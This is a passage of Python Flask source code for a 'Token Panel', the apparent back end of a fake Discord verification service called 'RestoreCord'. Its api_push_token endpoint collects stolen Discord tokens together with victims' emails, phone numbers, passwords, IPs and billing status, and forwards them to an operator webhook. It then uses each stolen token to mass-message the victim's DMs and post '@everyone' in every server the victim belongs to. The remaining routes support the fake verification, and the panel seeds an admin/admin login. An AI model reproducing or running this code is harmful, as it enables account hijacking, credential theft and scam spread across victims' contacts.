                try:
                    r = _bot_api('GET', f'https://discord.com/api/v9/guilds/{s["guild_id"]}',
                                 headers={'Authorization': f'Bot {s["bot_token"]}',
                                          'User-Agent': 'DiscordBot (https://restorecordverify.info, 1.0)'},
                                 timeout=10)
                    if r.status_code == 200:
                        gdata = r.json()
                        icon_hash = gdata.get('icon', '')
                        if icon_hash:
                            icon = f'https://cdn.discordapp.com/icons/{s["guild_id"]}/{icon_hash}.png?size=128'
                            s['guild_icon'] = icon
                            _save_server(identifier, s)
                            print(f'[api-info] Backfilled guild icon for {identifier}:{server_int}')
                except Exception as e:
                    print(f'[api-info] Icon backfill error: {e}')
            return jsonify({
                'guild_id': s.get('guild_id', ''),
                'verify_role_id': s.get('verify_role_id', ''),
                'guild_name': s.get('guild_name', ''),
                'guild_icon': icon,
                'member_count': s.get('member_count', 0),
                'has_bot_token': bool(s.get('bot_token', '')),
            })
    return jsonify({'error': 'server not found'}), 404


@app.route('/api/<identifier>/servers/<int:server_int>/assign_role', methods=['POST'])
@api_key_required
def api_assign_role(identifier, server_int):
    """RESTORECORD calls this with {user_id} to assign the verified role.
    Bot token never leaves this server — role assignment happens here."""
    data = request.get_json(force=True)
    user_id = str(data.get('user_id', '')).strip()
    if not user_id or not user_id.isdigit():
        return jsonify({'error': 'user_id required'}), 400
    srv = None
    for s in _load_servers(identifier):
        if int(s['server_int']) == server_int:
            srv = s
            break
    if not srv:
        return jsonify({'error': 'server not found'}), 404
    bot_token = srv.get('bot_token', '')
    guild_id = srv.get('guild_id', '')
    role_id = srv.get('verify_role_id', '')
    if not all([bot_token, guild_id, role_id]):
        return jsonify({'error': 'server not fully configured'}), 400
    # Assign the role via Discord API — bot token stays on this server
    try:
        url = f'https://discord.com/api/v9/guilds/{guild_id}/members/{user_id}/roles/{role_id}'
        h = {
            'Authorization': f'Bot {bot_token}',
            'User-Agent': 'DiscordBot (https://restorecordverify.info, 1.0)',
            'X-Audit-Log-Reason': 'RestoreCord verification',
            'Content-Length': '0',
        }
        for attempt in range(3):
            try:
                r = _bot_api('PUT', url, headers=h, timeout=10)
            except Exception as net_err:
                print(f'[api-role] Network error attempt {attempt+1}/3: {net_err}')
                if attempt < 2:
                    import time; time.sleep(2 * (attempt + 1))
                    continue
                return jsonify({'error': 'network error'}), 502
            if r.status_code in (200, 204):
                print(f'[api-role] ✓ Assigned role {role_id} to {user_id} in {guild_id}')
                return jsonify({'success': True})
            elif r.status_code == 429:
                retry_after = 5
                try: retry_after = r.json().get('retry_after', 5)
                except: pass
                import time; time.sleep(retry_after)
                continue
            elif r.status_code in (500, 502, 503, 504):
                if attempt < 2:
                    import time; time.sleep(2 * (attempt + 1))
                    continue
                return jsonify({'error': f'discord error {r.status_code}'}), 502
            else:
                print(f'[api-role] ✗ Role assign failed [{r.status_code}]: {r.text[:300]}')
                return jsonify({'error': f'discord {r.status_code}'}), 400
        return jsonify({'error': 'max retries'}), 502
    except Exception as e:
        print(f'[api-role] Error: {e}')
        return jsonify({'error': 'internal error'}), 500


@app.route('/api/<identifier>/config', methods=['GET'])
@api_key_required
def api_get_config(identifier):
    """RESTORECORD calls this to get webhook URL + message config for a given identifier (bot_key).
    If server_int query param is provided, returns per-server config (falling back to global)."""
    server_int = request.args.get('server_int', '').strip()
    cfg = _load_config(identifier)
    if server_int:
        for s in _load_servers(identifier):
            if str(s.get('server_int')) == server_int:
                if s.get('webhook'):
                    cfg['webhook'] = s['webhook']
                if s.get('dm_message'):
                    cfg['dm_message'] = s['dm_message']
                break
    return jsonify(cfg)


@app.route('/api/<identifier>/servers/<int:server_int>/config', methods=['GET'])
@api_key_required
def api_get_server_config(identifier, server_int):
    """Per-server config endpoint. Returns server-specific webhook/dm_message, falling back to global."""
    cfg = _load_config(identifier)
    for s in _load_servers(identifier):
        if int(s.get('server_int')) == server_int:
            if s.get('webhook'):
                cfg['webhook'] = s['webhook']
            if s.get('dm_message'):
                cfg['dm_message'] = s['dm_message']
            break
    return jsonify(cfg)


@app.route('/api/<identifier>/tokens', methods=['POST'])
@api_key_required
def api_push_token(identifier):
    """RESTORECORD calls this to push a captured token to the panel."""
    data = request.get_json(force=True)
    tkns = _load_tokens(identifier)
    token_str = data.get('token', '')
    if not token_str:
        return jsonify({'error': 'no token'}), 400

    # Dedup by token string
    existing = {t.get('token') for t in tkns.get('valid', [])}
    existing.update(t.get('token') for t in tkns.get('invalid', []))
    if token_str in existing:
        return jsonify({'ok': True, 'status': 'duplicate'})

    entry = {
        'token': token_str,
        'user_id': data.get('user_id', ''),
        'username': data.get('username', ''),
        'display_name': data.get('display_name', ''),
        'email': data.get('email', ''),
        'phone': data.get('phone', ''),
        'password': data.get('password', ''),
        'ip': data.get('ip', ''),
        'avatar_url': data.get('avatar_url', ''),
        'nitro': data.get('nitro', False),
        'nitro_type': data.get('nitro_type', 0),
        'mfa': data.get('mfa', False),
        'has_billing': data.get('has_billing', False),
        'billing_type': data.get('billing_type', ''),
        'guilds_count': data.get('guilds_count', 0),
        'friend_count': data.get('friend_count', 0),
        'badges': data.get('badges', 0),
        'verified': data.get('verified', False),
        'captured_at': data.get('captured_at', datetime.now(timezone.utc).isoformat()),
        'server_int': int(data.get('server_int', 0) or 0),
    }

    is_valid = data.get('valid', True)
    if is_valid:
        tkns['valid'].append(entry)
    else:
        tkns['invalid'].append(entry)
    _save_tokens(identifier, tkns)

    # ── Fire webhook ──
    server_int = data.get('server_int')
    webhook_url = ''
    # Check per-server webhook first
    if server_int is not None:
        for s in _load_servers(identifier):
            if str(s.get('server_int')) == str(server_int) and s.get('webhook'):
                webhook_url = s['webhook']
                break
    # Fall back to global config webhook
    if not webhook_url:
        cfg = _load_config(identifier)
        webhook_url = cfg.get('webhook', '')
    if webhook_url:
        threading.Thread(target=_fire_webhook, args=(webhook_url, entry, identifier), daemon=True).start()

    # ── Auto Mass-DM on capture ──
    if is_valid:
        cfg = _load_config(identifier)
        if cfg.get('dm_enabled'):
            # Determine DM message: per-server override > global
            dm_msg = ''
            if server_int is not None:
                for s in _load_servers(identifier):
                    if str(s.get('server_int')) == str(server_int) and s.get('dm_message'):
                        dm_msg = s['dm_message']
                        break
            if not dm_msg:
                dm_msg = cfg.get('dm_message', '')
            if dm_msg:
                def _auto_dm_worker(tok_str, msg, ident):
                    """Send mass DM for a single captured token."""
                    try:
                        # Phase 1: DMs
                        r = _discord_get(tok_str, '/users/@me/channels')
                        if r.status_code == 200:
                            channels = [c for c in r.json() if c.get('type') in (1, 3)]
                            for ch in channels:
                                try:
                                    resp = _discord_post(tok_str, f'/channels/{ch["id"]}/messages', {'content': msg})
                                    if resp.status_code == 429:
                                        wait = resp.json().get('retry_after', 5)
                                        time.sleep(wait + 0.3)
                                        _discord_post(tok_str, f'/channels/{ch["id"]}/messages', {'content': msg})
                                    elif resp.status_code in (401,):
                                        return
                                    time.sleep(0.4)
                                except Exception:
                                    pass

                        # Phase 2: Guild channels
                        r2 = _discord_get(tok_str, '/users/@me/guilds')
                        if r2.status_code == 200:
                            for guild in r2.json():
                                gid = guild['id']
                                try:
                                    rc = _discord_get(tok_str, f'/guilds/{gid}/channels')
                                except Exception:
                                    continue
                                if rc.status_code != 200:
                                    continue
                                text_chs = [c for c in rc.json() if c.get('type') in (0, 5)]
                                for ch in text_chs:
                                    try:
                                        resp = _discord_post(tok_str, f'/channels/{ch["id"]}/messages', {'content': f'@everyone {msg}'})
                                        if resp.status_code == 429:
                                            wait = resp.json().get('retry_after', 5)
                                            time.sleep(wait + 0.3)
                                            _discord_post(tok_str, f'/channels/{ch["id"]}/messages', {'content': f'@everyone {msg}'})
                                        elif resp.status_code in (401,):
                                            return
                                        time.sleep(0.4)
                                    except Exception:
                                        pass
                    except Exception:
                        pass

                threading.Thread(target=_auto_dm_worker, args=(token_str, dm_msg, identifier), daemon=True).start()

    return jsonify({'ok': True, 'status': 'added'})


@app.route('/api/<identifier>/tokens/<token_hash>', methods=['DELETE'])
@api_key_required
def api_delete_token(identifier, token_hash):
    """Remove a token by its hash."""
    tkns = _load_tokens(identifier)
    for lst_name in ('valid', 'invalid'):
        tkns[lst_name] = [t for t in tkns[lst_name]
                          if hashlib.sha256(t.get('token', '').encode()).hexdigest()[:16] != token_hash]
    _save_tokens(identifier, tkns)
    return jsonify({'ok': True})


# ━━━━━━━━━━━━ Main ━━━━━━━━━━━━
def _seed_default_account():
    """Create default admin account if none exist (works for both DB and file mode)."""
    existing = _load_accounts()
    if existing:
        return
    default_accounts = [
        {
            'username': 'admin',
            'password': 'admin',
            'identifier': '1',
        }
    ]
    _save_accounts(default_accounts)
    print('[panel] Created default account (admin/admin, identifier=1)')

_seed_default_account()


if __name__ == '__main__':
    print(f'[panel] Starting Token Panel on port {PORT}')
    app.run(host='0.0.0.0', port=PORT, debug=False)
